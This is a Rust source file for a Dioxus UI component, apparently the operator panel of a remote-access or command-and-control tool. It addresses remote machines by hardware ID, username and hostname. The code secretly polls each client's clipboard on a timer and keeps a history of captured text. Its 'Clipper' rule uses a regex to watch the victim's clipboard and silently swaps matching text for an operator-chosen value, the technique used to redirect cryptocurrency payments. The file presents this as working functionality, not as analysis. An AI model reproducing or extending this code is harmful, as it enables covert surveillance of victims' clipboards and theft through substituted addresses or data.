use crate::auth_state::AuthState;
use crate::tab_state::TabState;
use dioxus::prelude::*;
use shared::models::task::TaskResult;
use shared::models::clipboard::{ClipboardRequest, ClipboardResponse};
use lucide_dioxus::{Clipboard, CircleCheck, CircleX};
use regex::Regex;

pub mod get;
pub mod set;

use get::GetSection;
use set::SetSection;

#[component]
pub fn ClipboardManager(hwid: String) -> Element {
    let auth = use_context::<AuthState>();
    let tab_state = use_context::<TabState>();
    let display_name = tab_state.tabs.read()
        .iter()
        .find(|t| t.client_hwid.as_deref() == Some(hwid.as_str()))
        .map(|t| {
            let user = t.client_username.as_deref().unwrap_or("Unknown");
            let host = t.client_hostname.as_deref().unwrap_or("Unknown");
            format!("{}@{}", user, host)
        })
        .unwrap_or_else(|| hwid.chars().take(8).collect::<String>());
    
    // Remote client clipboard content
    let mut remote_text = use_signal(String::new);
    // Input text to set client clipboard
    let mut input_text = use_signal(String::new);
    
    let mut status_msg = use_signal(|| None::<String>);
    let mut is_error = use_signal(|| false);
    let mut loading = use_signal(|| false);
    let mut last_result_id = use_signal(|| 0i64);
    
    // Automated Polling & Replacement States
    let auto_get_enabled = use_signal(|| false);
    let auto_get_interval = use_signal(|| 10i32);
    
    let mut clipboard_history = use_signal(|| Vec::<(String, String)>::new());
    
    let auto_replace_enabled = use_signal(|| false);
    let regex_pattern = use_signal(String::new);
    let replacement_text = use_signal(String::new);
    
    // Compile regex in real-time to check for validity
    let is_regex_valid = use_memo(move || {
        let pat = regex_pattern();
        if pat.is_empty() {
            true
        } else {
            Regex::new(&pat).is_ok()
        }
    });

    // Dynamic Live Match Telemetry Preview
    let match_status = use_memo(move || {
        let enabled = auto_replace_enabled();
        let pattern = regex_pattern();
        let replacement = replacement_text();
        let text = remote_text();
        
        if !enabled {
            return ("standby".to_string(), "Inactive. Enable auto-replacement to begin testing rules.".to_string(), "".to_string());
        }
        if pattern.is_empty() || replacement.is_empty() {
            return ("pending_config".to_string(), "Waiting for regex pattern and replacement text to be specified...".to_string(), "".to_string());
        }
        
        match Regex::new(&pattern) {
            Ok(re) => {
                if re.is_match(&text) {
                    let matched_str = re.find(&text).map(|m| m.as_str().to_string()).unwrap_or_else(|| "Match".to_string());
                    ("match_found".to_string(), format!("MATCH DETECTED: '{}'", matched_str), format!("Clipboard will be replaced with: '{}'", replacement))
                } else {
                    let display_clip = if text.len() > 24 { format!("{}...", &text[..24]) } else { text.clone() };
                    ("no_match".to_string(), "Scanning clipboard... No match found yet.".to_string(), format!("Current clipboard: '{}'", if display_clip.is_empty() { "[empty]" } else { &display_clip }))
                }
            }
            Err(e) => {
                ("regex_error".to_string(), "Syntax Error in Regex Pattern".to_string(), e.to_string())
            }
        }
    });

    // Simulated terminal diagnostic logs with millisecond local timestamps
    let console_logs = use_memo(move || {
        let enabled = auto_replace_enabled();
        let pattern = regex_pattern();
        let replacement = replacement_text();
        let text = remote_text();
        
        let now_str = chrono::Local::now().format("%H:%M:%S").to_string();
        
        let mut logs = Vec::new();
        
        if !enabled {
            logs.push(format!("[{}] [SYSTEM] Telemetry engine in STANDBY state.", now_str));
            logs.push(format!("[{}] [INFO] Enable Auto-Replacement to register active triggers.", now_str));
        } else if pattern.is_empty() || replacement.is_empty() {
            logs.push(format!("[{}] [SYSTEM] Telemetry engine INITIALIZED.", now_str));
            logs.push(format!("[{}] [WARN] Configuration INCOMPLETE. Awaiting patterns...", now_str));
        } else {
            match Regex::new(&pattern) {
                Ok(re) => {
                    logs.push(format!("[{}] [SYSTEM] Clipper rule compiled and registered.", now_str));
                    logs.push(format!("[{}] [SCAN] Actively parsing client clipboard stream...", now_str));
                    
                    let display_pat = if pattern.len() > 16 { format!("{}...", &pattern[..16]) } else { pattern.clone() };
                    let display_repl = if replacement.len() > 16 { format!("{}...", &replacement[..16]) } else { replacement.clone() };
                    logs.push(format!("[{}] [INFO] Rule: \"{}\" => \"{}\"", now_str, display_pat, display_repl));
                    
                    if re.is_match(&text) {
                        let matched_str = re.find(&text).map(|m| m.as_str().to_string()).unwrap_or_else(|| "Match".to_string());
                        let display_match = if matched_str.len() > 16 { format!("{}...", &matched_str[..16]) } else { matched_str };
                        logs.push(format!("[{}] [ALERT] MATCH DETECTED: \"{}\"", now_str, display_match));
                        if text == replacement {
                            logs.push(format!("[{}] [OK] Clipboard matches replacement. Idle.", now_str));
                        } else {
                            logs.push(format!("[{}] [ACTION] Replacing with target: \"{}\"", now_str, display_repl));
                        }
                    } else {
                        let display_clip = if text.len() > 16 { format!("{}...", &text[..16]) } else { text.clone() };
                        let display_val = if display_clip.is_empty() { "[empty]".to_string() } else { format!("\"{}\"", display_clip) };
                        logs.push(format!("[{}] [STATUS] Current clipboard: {}", now_str, display_val));
                        logs.push(format!("[{}] [SCAN] Scanning... No pattern matches.", now_str));
                    }
                }
                Err(e) => {
                    logs.push(format!("[{}] [SYSTEM] Rule compilation initiated.", now_str));
                    let err_display = e.to_string();
                    let truncated_err = if err_display.len() > 36 { format!("{}...", &err_display[..36]) } else { err_display };
                    logs.push(format!("[{}] [ERROR] Regex compile error: {}", now_str, truncated_err));
                    logs.push(format!("[{}] [FAIL] Telemetry scanner compilation failed.", now_str));
                }
            }
        }
        
        logs
    });

    // Fetch initial clipboard content on mount
    let fetch_init = {
        let hwid = hwid.clone();
        move || {
            let hwid = hwid.clone();
            spawn(async move {
                let api_url = AuthState::api_url();
                if let Some(client) = auth.api_client() {
                    let url = format!("{}/api/clients/{}/results?plugin_id=9&desc=true", api_url, hwid);
                    if let Ok(resp) = client.get(&url).send().await {
                        if let Ok(results) = resp.json::<Vec<TaskResult>>().await {
                            if let Some(first) = results.first() {
                                last_result_id.set(first.id);
                            }
                            for result in results.iter() {
                                if let Some(data) = &result.data {
                                    if let Ok(ClipboardResponse::Text { text }) = serde_json::from_value::<ClipboardResponse>(data.clone()) {
                                        remote_text.set(text);
                                        break;
                                    }
                                }
                            }
                        }
                    }
                }
            });
        }
    };
    
    let fetch_init_clone = fetch_init.clone();
    use_effect(move || {
        fetch_init_clone();
    });
    
    // Periodic background polling loop for results
    let poll_hwid = hwid.clone();
    use_future(move || {
        let poll_hwid = poll_hwid.clone();
        async move {
            loop {
                crate::sleep(std::time::Duration::from_secs(3)).await;
                if poll_hwid.is_empty() {
                    continue;
                }
                let api_url = AuthState::api_url();
                if let Some(client) = auth.api_client() {
                    let url = format!("{}/api/clients/{}/results?plugin_id=9&desc=true", api_url, poll_hwid);
                    if let Ok(resp) = client.get(&url).send().await {
                        if let Ok(results) = resp.json::<Vec<TaskResult>>().await {
                            for result in results.iter() {
                                if let Some(data) = &result.data {
                                    if let Ok(clip_resp) = serde_json::from_value::<ClipboardResponse>(data.clone()) {
                                        match clip_resp {
                                            ClipboardResponse::Text { text } => {
                                                if result.id > last_result_id() {
                                                    last_result_id.set(result.id);
                                                    remote_text.set(text);
                                                    status_msg.set(Some("Received remote clipboard text!".to_string()));
                                                    is_error.set(false);
                                                }
                                            }
                                            ClipboardResponse::Success { message } => {
                                                if result.id > last_result_id() {
                                                    last_result_id.set(result.id);
                                                    status_msg.set(Some(message));
                                                    is_error.set(false);
                                                }
                                            }
                                            ClipboardResponse::Error(err) => {
                                                if result.id > last_result_id() {
                                                    last_result_id.set(result.id);
                                                    status_msg.set(Some(format!("Remote error: {}", err)));
                                                    is_error.set(true);
                                                }
                                            }
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
    });

    // Auto-Get Timer Loop
    let auto_get_hwid = hwid.clone();
    use_future(move || {
        let hwid = auto_get_hwid.clone();
        async move {
            loop {
                let interval = *auto_get_interval.read();
                let enabled = *auto_get_enabled.read();
                
                if enabled && !hwid.is_empty() {
                    let api_url = AuthState::api_url();
                    if let Some(client) = auth.api_client() {
                        let url = format!("{}/api/clients/{}/clipboard", api_url, hwid);
                        let req = ClipboardRequest::GetText;
                        let _ = client.post(&url).json(&req).send().await;
                    }
                }
                
                let sleep_secs = interval.max(2) as u64;
                crate::sleep(std::time::Duration::from_secs(sleep_secs)).await;
            }
        }
    });

    // Auto-Replacement (Clipper) Logic
    let auto_repl_hwid = hwid.clone();
    use_effect(move || {
        let text = remote_text();
        let enabled = *auto_replace_enabled.read();
        let pattern_str = regex_pattern();
        let replacement = replacement_text();
        
        if enabled && !text.is_empty() && !pattern_str.is_empty() && !replacement.is_empty() {
            if let Ok(re) = Regex::new(&pattern_str) {
                if re.is_match(&text)
                    && text != replacement {
                        let hwid = auto_repl_hwid.clone();
                        let replacement_clone = replacement.clone();
                        
                        spawn(async move {
                            let api_url = AuthState::api_url();
                            if let Some(client) = auth.api_client() {
                                let url = format!("{}/api/clients/{}/clipboard", api_url, hwid);
                                let req = ClipboardRequest::SetText { text: replacement_clone };
                                let _ = client.post(&url).json(&req).send().await;
                            }
                        });
                    }
            }
        }
    });

    // Background Clipboard Capture History Ledger effect
    let remote_text_for_history = remote_text.clone();
    use_effect(move || {
        let txt = remote_text_for_history();
        if !txt.is_empty() {
            let mut hist = clipboard_history.write();
            if hist.first().map(|(_, t)| t) != Some(&txt) {
                let timestamp = chrono::Local::now().format("%H:%M:%S").to_string();
                hist.insert(0, (timestamp, txt));
                if hist.len() > 30 {
                    hist.truncate(30);
                }
            }
        }
    });

    // Get Text action
    let mut get_text = {
        let hwid = hwid.clone();
        move |_| {
            let hwid = hwid.clone();
            loading.set(true);
            status_msg.set(Some("Requesting client clipboard...".to_string()));
            is_error.set(false);
            spawn(async move {
                let api_url = AuthState::api_url();
                if let Some(client) = auth.api_client() {
                    let url = format!("{}/api/clients/{}/clipboard", api_url, hwid);
                    let req = ClipboardRequest::GetText;
                    match client.post(&url).json(&req).send().await {
                        Ok(resp) if resp.status().is_success() => {
                            status_msg.set(Some("Get clipboard task queued.".to_string()));
                        }
                        Ok(resp) => {
                            status_msg.set(Some(format!("Request failed: HTTP {}", resp.status())));
                            is_error.set(true);
                        }
                        Err(e) => {
                            status_msg.set(Some(format!("Network error: {}", e)));
                            is_error.set(true);
                        }
                    }
                }
                loading.set(false);
            });
        }
    };

    // Set Text action
    let mut set_text = {
        let hwid = hwid.clone();
        move |_| {
            let hwid = hwid.clone();
            let text = input_text();
            if text.is_empty() {
                status_msg.set(Some("Cannot set empty text.".to_string()));
                is_error.set(true);
                return;
            }
            loading.set(true);
            status_msg.set(Some("Setting client clipboard...".to_string()));
            is_error.set(false);
            spawn(async move {
                let api_url = AuthState::api_url();
                if let Some(client) = auth.api_client() {
                    let url = format!("{}/api/clients/{}/clipboard", api_url, hwid);
                    let req = ClipboardRequest::SetText { text };
                    match client.post(&url).json(&req).send().await {
                        Ok(resp) if resp.status().is_success() => {
                            status_msg.set(Some("Set clipboard task queued.".to_string()));
                            input_text.set(String::new());
                        }
                        Ok(resp) => {
                            status_msg.set(Some(format!("Request failed: HTTP {}", resp.status())));
                            is_error.set(true);
                        }
                        Err(e) => {
                            status_msg.set(Some(format!("Network error: {}", e)));
                            is_error.set(true);
                        }
                    }
                }
                loading.set(false);
            });
        }
    };

    // Copy remote text to operator clipboard (JavaScript helper)
    let copy_to_operator_clipboard = move |_| {
        let text = remote_text();
        let eval_instance = document::eval(&format!(
            "navigator.clipboard.writeText({:?});",
            text
        ));
        spawn(async move {
            let _ = eval_instance.await;
            status_msg.set(Some("Copied to operator clipboard!".to_string()));
            is_error.set(false);
        });
    };

    rsx! {
        div {
            class: "h-full flex flex-col font-['Inter'] text-[var(--text-primary)] bg-transparent",
            
            // Standard Toolbar
            div {
                class: "flex items-center justify-between px-3 py-2 bg-[var(--surface-glass)] border-b border-[var(--border-subtle)] shrink-0",
                
                // Left
                div {
                    class: "flex items-center gap-2",
                    Clipboard { size: 13, style: "color: var(--accent);" }
                    span { class: "text-xs font-medium text-[var(--text-primary)]", "{display_name}" }
                }

                // Right
                div { class: "flex items-center gap-2" }
            }

            // Main Content Area
            div {
                class: "flex-1 flex flex-col overflow-hidden bg-[#0a0a0f] p-4 gap-4",

                // Status alert banner
                if let Some(msg) = status_msg() {
                    div {
                        class: "flex items-center gap-2 px-4 py-2 rounded text-sm transition-colors shrink-0",
                        style: if is_error() {
                            "background: rgba(255,51,51,0.1); border: 1px solid rgba(255,51,51,0.2); color: var(--severity-high);"
                        } else {
                            "background: rgba(0,208,132,0.1); border: 1px solid rgba(0,208,132,0.2); color: var(--status-online);"
                        },
                        if is_error() {
                            CircleX { size: 14 }
                        } else {
                            CircleCheck { size: 14 }
                        }
                        span { class: "font-semibold", "{msg}" }
                    }
                }

                // Asymmetric Dashboard Layout
                div {
                    class: "flex-1 grid grid-cols-12 gap-5 min-h-0 overflow-hidden",
                
                    div {
                        class: "col-span-5 h-full overflow-hidden",
                        SetSection {
                            input_text,
                            loading: loading(),
                            auto_replace_enabled,
                            regex_pattern,
                            replacement_text,
                            is_regex_valid: is_regex_valid(),
                            match_status: match_status(),
                            console_logs: console_logs(),
                            on_set_text: move |_| set_text(()),
                        }
                    }

                    div {
                        class: "col-span-7 h-full overflow-hidden",
                        GetSection {
                            remote_text: remote_text(),
                            loading: loading(),
                            auto_get_enabled,
                            auto_get_interval,
                            clipboard_history,
                            on_get_text: move |_| get_text(()),
                            on_copy_to_operator: move |_| copy_to_operator_clipboard(()),
                            on_restore_history: move |text| input_text.set(text),
                        }
                    }
                }
            }
        }
    }
}
